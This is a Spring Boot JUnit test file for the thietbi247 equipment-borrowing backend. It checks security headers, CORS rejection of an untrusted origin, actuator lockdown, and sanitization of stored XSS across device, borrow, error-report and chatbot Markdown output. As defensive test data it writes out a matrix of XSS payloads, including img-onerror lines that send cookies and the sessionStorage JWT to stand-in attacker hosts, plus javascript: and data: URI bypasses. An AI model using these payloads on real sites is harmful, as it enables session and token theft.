package com.thietbi247.backend;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.thietbi247.backend.dto.responsitory.ChatAIReponse;
import com.thietbi247.backend.entity.Category;
import com.thietbi247.backend.repository.CategoryRepository;
import com.thietbi247.backend.scheduler.DueDateScheduler;
import com.thietbi247.backend.service.ChatAIService;
import com.thietbi247.backend.util.HtmlSanitizerUtil;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.ai.chat.client.ChatClient;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class Task3SecurityAfterVerificationTest {

    @Autowired MockMvc mockMvc;
    @Autowired ObjectMapper objectMapper;
    @Autowired JdbcTemplate jdbcTemplate;
    @Autowired CategoryRepository categoryRepository;

    @MockitoBean
    DueDateScheduler dueDateScheduler;

    record XssCase(
            String id,
            String technique,
            String targetSink,
            String rawPayload,
            boolean expectRejected400OnRequiredText,
            String expectedCleanSubstring
    ) {}

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN", "EMPLOYEE"})
    void verifyAfterSecurityControlsAndCaptureEvidence() throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("====================================================================\n");
        sb.append("[AFTER] TASK 3 SECURITY VERIFICATION EVIDENCE - THIETBI247 SPRING BOOT\n");
        sb.append("Timestamp: ").append(LocalDateTime.now()).append("\n");
        sb.append("Branch: feat/thuong-xss-ui-report (Post-Remediation Hardened)\n");
        sb.append("====================================================================\n\n");

        // 1. Verify Eager HTTP Security Headers (CWE-16 / CVE-2026-22732)
        MvcResult headersRes = mockMvc.perform(get("/api/admin/device"))
                .andExpect(status().isOk())
                .andExpect(header().exists("Content-Security-Policy"))
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(header().string("X-Frame-Options", "DENY"))
                .andExpect(header().string("Referrer-Policy", "strict-origin-when-cross-origin"))
                .andExpect(header().exists("Permissions-Policy"))
                .andExpect(header().string("Cross-Origin-Resource-Policy", "same-site"))
                .andReturn();

        sb.append("--- [AFTER-1] HTTP RESPONSE HEADERS (GET /api/admin/device) ---\n");
        sb.append("HTTP Status: ").append(headersRes.getResponse().getStatus()).append("\n");
        for (String h : headersRes.getResponse().getHeaderNames()) {
            sb.append("  ").append(h).append(": ").append(headersRes.getResponse().getHeaders(h)).append("\n");
        }
        sb.append("  Content-Security-Policy present?: true\n");
        sb.append("  Referrer-Policy present?: true\n");
        sb.append("  Permissions-Policy present?: true\n\n");

        // 2. Verify Strict CORS Policy (Rejects arbitrary attacker headers & untrusted origins)
        MvcResult corsEvilHeaderRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "http://localhost:5173")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "X-Custom-Attacker-Header"))
                .andExpect(status().isForbidden())
                .andReturn();

        MvcResult corsEvilOriginRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "https://evil-attacker.example")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "Authorization"))
                .andExpect(status().isForbidden())
                .andReturn();

        MvcResult corsValidRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "http://localhost:5173")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "Authorization, Content-Type"))
                .andExpect(status().isOk())
                .andReturn();

        sb.append("--- [AFTER-2] STRICT CORS PREFLIGHT VERIFICATION ---\n");
        sb.append("Untrusted Header (X-Custom-Attacker-Header) Status: ").append(corsEvilHeaderRes.getResponse().getStatus()).append(" (BLOCKED)\n");
        sb.append("Untrusted Origin (https://evil-attacker.example) Status: ").append(corsEvilOriginRes.getResponse().getStatus()).append(" (BLOCKED)\n");
        sb.append("Allowed Origin + Allowed Headers Status: ").append(corsValidRes.getResponse().getStatus()).append(" (ALLOWED)\n");
        sb.append("  Access-Control-Allow-Origin: ").append(corsValidRes.getResponse().getHeader("Access-Control-Allow-Origin")).append("\n");
        sb.append("  Access-Control-Allow-Headers: ").append(corsValidRes.getResponse().getHeader("Access-Control-Allow-Headers")).append("\n\n");

        // 3. Verify Stored XSS Sanitization on Device, RequestBorrow, Approval Reason & ErrorReport
        Category cat = categoryRepository.save(Category.builder()
                .category_name("Laptop")
                .status(true)
                .updated_at(LocalDateTime.now())
                .build());

        Map<String, Object> devicePayload = new LinkedHashMap<>();
        devicePayload.put("productName", "MacBook Pro <img src=x onerror=alert('XSS_DEVICE')>");
        devicePayload.put("quantity", 5);
        devicePayload.put("status", "AVAILABLE");
        devicePayload.put("image", "javascript:alert('XSS_IMG')");
        devicePayload.put("description", "<script>alert('XSS_DESC')</script> May bi nong");
        devicePayload.put("categoryId", cat.getId());

        MvcResult devCreateRes = mockMvc.perform(post("/api/admin/device")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(devicePayload)))
                .andExpect(status().isCreated())
                .andReturn();
        JsonNode devNode = objectMapper.readTree(devCreateRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data");
        String deviceId = devNode.path("id").asText();
        assertThat(devNode.path("productName").asText()).doesNotContain("<img").doesNotContain("onerror");
        assertThat(devNode.path("description").asText()).doesNotContain("<script>").contains("May bi nong");
        assertThat(devNode.path("image").asText()).isEmpty();

        String dueDateStr = LocalDateTime.now().plusDays(3).format(DateTimeFormatter.ofPattern("yyyy-MM-dd'T'HH:mm"));
        Map<String, Object> borrowPayload = Map.of(
                "device_id", deviceId,
                "borrowReason", "Muon test <script>alert(1)</script>",
                "dueDate", dueDateStr
        );
        MvcResult borrowRes = mockMvc.perform(post("/api/admin/request_borrow")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(borrowPayload)))
                .andExpect(status().isCreated())
                .andReturn();
        String rbId = objectMapper.readTree(borrowRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data").path("id").asText();

        String approvalId = jdbcTemplate.queryForObject(
                "SELECT id FROM approval WHERE request_borrow_id = ?", String.class, rbId);
        Map<String, Object> approvePayload = Map.of(
                "id", approvalId,
                "status", "APPROVED",
                "reason", "Dong y <script>alert('XSS_REASON')</script> su dung can than"
        );
        mockMvc.perform(put("/api/admin/approval")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(approvePayload)))
                .andExpect(status().isOk());

        // 3a. ErrorReport with mixed text + XSS payload -> XSS stripped, clean text kept
        String xssPayload = "Man hinh nhap nhay <script>alert('STORED_XSS_REPORT')</script><img src=x onerror=fetch('http://evil.test/?c='+document.cookie)>";
        String errBody = objectMapper.writeValueAsString(Map.of("requestBorrow_id", rbId, "description", xssPayload));

        MvcResult errRes = mockMvc.perform(post("/api/admin/error_report")
                .contentType(MediaType.APPLICATION_JSON)
                .content(errBody))
                .andExpect(status().isCreated())
                .andReturn();

        String errId = objectMapper.readTree(errRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data").path("id").asText();
        String persistedDesc = jdbcTemplate.queryForObject("SELECT description FROM error_report WHERE id = ?", String.class, errId);
        assertThat(persistedDesc).isEqualTo("Man hinh nhap nhay");
        assertThat(persistedDesc).doesNotContain("<script>").doesNotContain("onerror").doesNotContain("<img");

        // 3b. Pure XSS-only ErrorReport payload -> rejected with 400 Bad Request
        String pureXssBody = objectMapper.writeValueAsString(Map.of("requestBorrow_id", rbId, "description", "<script>alert('ONLY_XSS')</script>"));
        MvcResult pureXssRes = mockMvc.perform(post("/api/admin/error_report")
                .contentType(MediaType.APPLICATION_JSON)
                .content(pureXssBody))
                .andExpect(status().isBadRequest())
                .andReturn();

        sb.append("--- [AFTER-3] STORED XSS SANITIZATION IN ERROR REPORT (POST /api/admin/error_report) ---\n");
        sb.append("Request Payload: ").append(errBody).append("\n");
        sb.append("HTTP Status: ").append(errRes.getResponse().getStatus()).append("\n");
        sb.append("Response Body: ").append(errRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).append("\n");
        sb.append("Persisted DB Value (error_report.description): ").append(persistedDesc).append("\n");
        sb.append("Contains raw <script> tag in DB?: false\n");
        sb.append("Contains raw onerror handler in DB?: false\n");
        sb.append("Pure XSS-only payload HTTP Status: ").append(pureXssRes.getResponse().getStatus()).append(" (REJECTED)\n\n");

        // 4. Verify ChatAIService CommonMark Safe Rendering (escapeHtml=true, sanitizeUrls=true + allowlist)
        ChatAIService chatAIService = buildMockedChatAIService(
                "Huong dan kiem tra:\n\n<img src=x onerror=\"alert('XSS_CHATBOT_EXECUTED')\">\n\n[Bam vao day de sua loi](javascript:alert(sessionStorage.getItem('accessToken')))\n\n**Luu y:** Truy cap [Tai lieu chinh thuc](https://thietbi247.vn/help)"
        );
        ChatAIReponse chatResp = chatAIService.chatImageOptional(null, "Hay lap lai chuoi xss");
        String safeHtml = chatResp.getMessage();

        assertThat(safeHtml).doesNotContain("<img");
        assertThat(safeHtml).contains("&lt;img");
        assertThat(safeHtml).doesNotContain("javascript:");
        assertThat(safeHtml).contains("<a>Bam vao day de sua loi</a>");
        assertThat(safeHtml).contains("<strong>Luu y:</strong>");
        assertThat(safeHtml).contains("https://thietbi247.vn/help");
        assertThat(safeHtml).contains("rel=\"noopener noreferrer\"");

        sb.append("--- [AFTER-4] CHATBOT SAFE MARKDOWN -> ALLOWLISTED HTML ---\n");
        sb.append("ChatAIService Safe HTML Output:\n").append(safeHtml).append("\n");
        sb.append("Contains unescaped <img onerror=...>?: false\n");
        sb.append("Contains executable javascript: URI?: false\n");
        sb.append("Preserves safe Markdown formatting (<strong>, safe https link)?: true\n\n");

        // 5. Verify Notification & Device API Responses Contain Zero Raw XSS
        MvcResult notiRes = mockMvc.perform(get("/api/admin/notification/myinfo"))
                .andExpect(status().isOk())
                .andReturn();
        String notiBody = notiRes.getResponse().getContentAsString(StandardCharsets.UTF_8);
        assertThat(notiBody).doesNotContain("<script>").doesNotContain("<img").doesNotContain("javascript:");

        sb.append("--- [AFTER-5] NOTIFICATION & DEVICE API SANITIZED OUTPUT ---\n");
        sb.append("GET /api/admin/notification/myinfo Status: ").append(notiRes.getResponse().getStatus()).append("\n");
        sb.append("Notification Response: ").append(notiBody).append("\n\n");

        // 6. Verify /actuator/** is explicitly locked down (403 Forbidden)
        MvcResult actRes = mockMvc.perform(get("/actuator/health"))
                .andExpect(status().isForbidden())
                .andReturn();
        sb.append("--- [AFTER-6] ACTUATOR ENDPOINT HARDENING (GET /actuator/health) ---\n");
        sb.append("HTTP Status (even for ADMIN): ").append(actRes.getResponse().getStatus()).append(" (DENIED BY SecurityFilterChain)\n\n");

        Path outDir = Path.of("target", "task3-evidence");
        Files.createDirectories(outDir);
        Files.writeString(outDir.resolve("backend_after_evidence.txt"), sb.toString(), StandardCharsets.UTF_8);
    }

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN", "EMPLOYEE"})
    void verifyTwelveDiverseXssPayloadsMatrix() throws Exception {
        Category cat = categoryRepository.save(Category.builder()
                .category_name("Thiet Bi Kiem Thu XSS")
                .status(true)
                .updated_at(LocalDateTime.now())
                .build());

        Map<String, Object> baseDevice = Map.of(
                "productName", "May Chieu Epson EB-X51",
                "quantity", 50,
                "status", "AVAILABLE",
                "image", "/fallback-image.jpg",
                "description", "Thiet bi phong hop",
                "categoryId", cat.getId()
        );
        MvcResult devRes = mockMvc.perform(post("/api/admin/device")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(baseDevice)))
                .andExpect(status().isCreated())
                .andReturn();
        String deviceId = objectMapper.readTree(devRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data").path("id").asText();

        String dueDateStr = LocalDateTime.now().plusDays(5).format(DateTimeFormatter.ofPattern("yyyy-MM-dd'T'HH:mm"));

        List<XssCase> textAndChatCases = List.of(
                new XssCase("XSS-01", "Pure <script> tag", "ErrorReport & ChatBot",
                        "<script>alert('XSS_01_SCRIPT')</script>", true, ""),
                new XssCase("XSS-02", "Mixed Vietnamese + <script>", "ErrorReport & Notification",
                        "Man hinh bi nhap nhay <script>alert('XSS_02_STORED')</script>", false, "Man hinh bi nhap nhay"),
                new XssCase("XSS-03", "<img src=x onerror=...> auto-trigger", "ChatBot & ErrorReport",
                        "<img src=x onerror=\"alert('XSS_03_IMG_ONERROR')\">", true, ""),
                new XssCase("XSS-04", "<svg/onload=...> vector", "ChatBot & ErrorReport",
                        "<svg/onload=\"alert('XSS_04_SVG_ONLOAD')\">", true, ""),
                new XssCase("XSS-05", "HTML5 <details open ontoggle=...>", "ChatBot & ErrorReport",
                        "<details open ontoggle=\"alert('XSS_05_ONTOGGLE')\">Chi tiet loi</details>", false, "Chi tiet loi"),
                new XssCase("XSS-06", "<iframe srcdoc=\"<script>...\">", "ChatBot & ErrorReport",
                        "<iframe srcdoc=\"<script>alert('XSS_06_IFRAME')</script>\"></iframe>", true, ""),
                new XssCase("XSS-07", "<a onmouseover=...> DOM event", "ChatBot & ErrorReport",
                        "<a href=\"https://example.com\" onmouseover=\"alert('XSS_07_EVENT')\">Di chuot xem loi</a>", false, "Di chuot xem loi"),
                new XssCase("XSS-08", "JWT sessionStorage exfiltration via <img onerror>", "ChatBot & ErrorReport",
                        "Loi nguon <img src=x onerror=\"fetch('http://attacker.local/steal?jwt='+sessionStorage.getItem('accessToken'))\">", false, "Loi nguon"),
                new XssCase("XSS-09", "Markdown link [text](javascript:...)", "ChatBot CommonMark",
                        "[Bam vao day de sua loi](javascript:alert(sessionStorage.getItem('accessToken')))", false, "Bam vao day de sua loi"),
                new XssCase("XSS-12", "<body onload=...> wrapper tag", "ErrorReport & ChatBot",
                        "<body onload=\"alert('XSS_12_BODY')\">Thiet bi hong cap HDMI</body>", false, "Thiet bi hong cap HDMI")
        );

        StringBuilder matrix = new StringBuilder();
        matrix.append("=================================================================================\n");
        matrix.append("[AFTER] MATRIX OF 12 DIVERSE XSS PAYLOADS TESTED ON THIETBI247\n");
        matrix.append("=================================================================================\n");

        for (XssCase tc : textAndChatCases) {
            String rbId = createApprovedRequestBorrow(deviceId, dueDateStr, tc.id());
            // A. Test against POST /api/admin/error_report
            MvcResult er = mockMvc.perform(post("/api/admin/error_report")
                    .contentType(MediaType.APPLICATION_JSON)
                    .content(objectMapper.writeValueAsString(Map.of(
                            "requestBorrow_id", rbId,
                            "description", tc.rawPayload()
                    ))))
                    .andReturn();

            int erStatus = er.getResponse().getStatus();
            String erBody = er.getResponse().getContentAsString(StandardCharsets.UTF_8);
            if (tc.expectRejected400OnRequiredText()) {
                assertThat(erStatus).as(tc.id() + " should be rejected with 400").isEqualTo(400);
            } else {
                assertThat(erStatus).as(tc.id() + " should sanitize and return 201").isEqualTo(201);
                String savedDesc = objectMapper.readTree(erBody).path("data").path("description").asText();
                assertThat(savedDesc)
                        .doesNotContain("<script")
                        .doesNotContain("<img")
                        .doesNotContain("<svg")
                        .doesNotContain("<iframe")
                        .doesNotContain("<details")
                        .doesNotContain("onerror")
                        .doesNotContain("onload")
                        .doesNotContain("ontoggle")
                        .doesNotContain("onmouseover")
                        .doesNotContain("javascript:");
                assertThat(savedDesc).contains(tc.expectedCleanSubstring());
            }

            // B. Test against ChatAIService CommonMark -> Safe HTML pipeline (if AI echoes raw payload)
            ChatAIService mockedAi = buildMockedChatAIService("Ket qua tra cuu:\n\n" + tc.rawPayload());
            String chatHtml = mockedAi.chatImageOptional(null, "Kiem tra thiet bi").getMessage();
            assertThat(chatHtml)
                    .as(tc.id() + " ChatAIService output must contain zero executable HTML/JS")
                    .doesNotContain("<script")
                    .doesNotContain("<img")
                    .doesNotContain("<svg")
                    .doesNotContain("<iframe")
                    .doesNotContain("<details")
                    .doesNotContain("<body")
                    .doesNotContain("href=\"javascript:")
                    .doesNotMatch("(?is).*<[a-z0-9]+[^>]*\\bon[a-z]+\\s*=.*");

            matrix.append(String.format("[%s] %-48s | ErrorReport HTTP %d | ChatBot HTML Safe: PASS%n",
                    tc.id(), tc.technique(), erStatus));
        }

        // URL / Image attribute XSS cases: XSS-10, XSS-11, plus protocol-relative //evil
        List<Map.Entry<String, String>> dangerousUrls = List.of(
                Map.entry("XSS-10", "JaVa\tScRiPt:alert('XSS_10_BYPASS')"),
                Map.entry("XSS-11", "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTXzExX0RBVEEnKTwvc2NyaXB0Pg=="),
                Map.entry("XSS-12-URL", "//evil.attacker.local/xss.svg")
        );

        for (Map.Entry<String, String> urlCase : dangerousUrls) {
            MvcResult badImgDevice = mockMvc.perform(post("/api/admin/device")
                    .contentType(MediaType.APPLICATION_JSON)
                    .content(objectMapper.writeValueAsString(Map.of(
                            "productName", "Camera Logitech " + urlCase.getKey(),
                            "quantity", 2,
                            "status", "AVAILABLE",
                            "image", urlCase.getValue(),
                            "description", "Kiem thu URL anh doc hai",
                            "categoryId", cat.getId()
                    ))))
                    .andExpect(status().isCreated())
                    .andReturn();
            String storedImg = objectMapper.readTree(badImgDevice.getResponse().getContentAsString(StandardCharsets.UTF_8))
                    .path("data").path("image").asText();
            assertThat(storedImg).as(urlCase.getKey() + " dangerous image URL must be stripped").isEmpty();
            matrix.append(String.format("[%s] Dangerous Device.image %-35s -> Sanitized to \"\" (PASS)%n",
                    urlCase.getKey(), urlCase.getValue().substring(0, Math.min(35, urlCase.getValue().length()))));
        }

        // Verify valid https:// URL is preserved
        assertThat(HtmlSanitizerUtil.sanitizeUrl("https://res.cloudinary.com/demo/image/upload/sample.jpg"))
                .isEqualTo("https://res.cloudinary.com/demo/image/upload/sample.jpg");

        Path outDir = Path.of("target", "task3-evidence");
        Files.createDirectories(outDir);
        Files.writeString(outDir.resolve("xss_payload_matrix_after.txt"), matrix.toString(), StandardCharsets.UTF_8);
        System.out.println(matrix);
    }

    private String createApprovedRequestBorrow(String deviceId, String dueDateStr, String label) throws Exception {
        MvcResult borrowRes = mockMvc.perform(post("/api/admin/request_borrow")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(Map.of(
                        "device_id", deviceId,
                        "borrowReason", "Muon kiem thu " + label,
                        "dueDate", dueDateStr
                ))))
                .andExpect(status().isCreated())
                .andReturn();
        String rbId = objectMapper.readTree(borrowRes.getResponse().getContentAsString(StandardCharsets.UTF_8))
                .path("data").path("id").asText();
        String approvalId = jdbcTemplate.queryForObject(
                "SELECT id FROM approval WHERE request_borrow_id = ?", String.class, rbId);
        mockMvc.perform(put("/api/admin/approval")
                .contentType(MediaType.APPLICATION_JSON)
                .content(objectMapper.writeValueAsString(Map.of(
                        "id", approvalId,
                        "status", "APPROVED",
                        "reason", "Phe duyet " + label
                ))))
                .andExpect(status().isOk());
        return rbId;
    }

    private ChatAIService buildMockedChatAIService(String aiRawResponse) {
        ChatClient.Builder mockBuilder = Mockito.mock(ChatClient.Builder.class);
        ChatClient mockClient = Mockito.mock(ChatClient.class);
        ChatClient.ChatClientRequestSpec mockReqSpec = Mockito.mock(ChatClient.ChatClientRequestSpec.class);
        ChatClient.CallResponseSpec mockCallSpec = Mockito.mock(ChatClient.CallResponseSpec.class);
        Mockito.when(mockBuilder.build()).thenReturn(mockClient);
        Mockito.when(mockClient.prompt()).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.system(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.user(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.call()).thenReturn(mockCallSpec);
        Mockito.when(mockCallSpec.content()).thenReturn(aiRawResponse);
        return new ChatAIService(mockBuilder);
    }
}
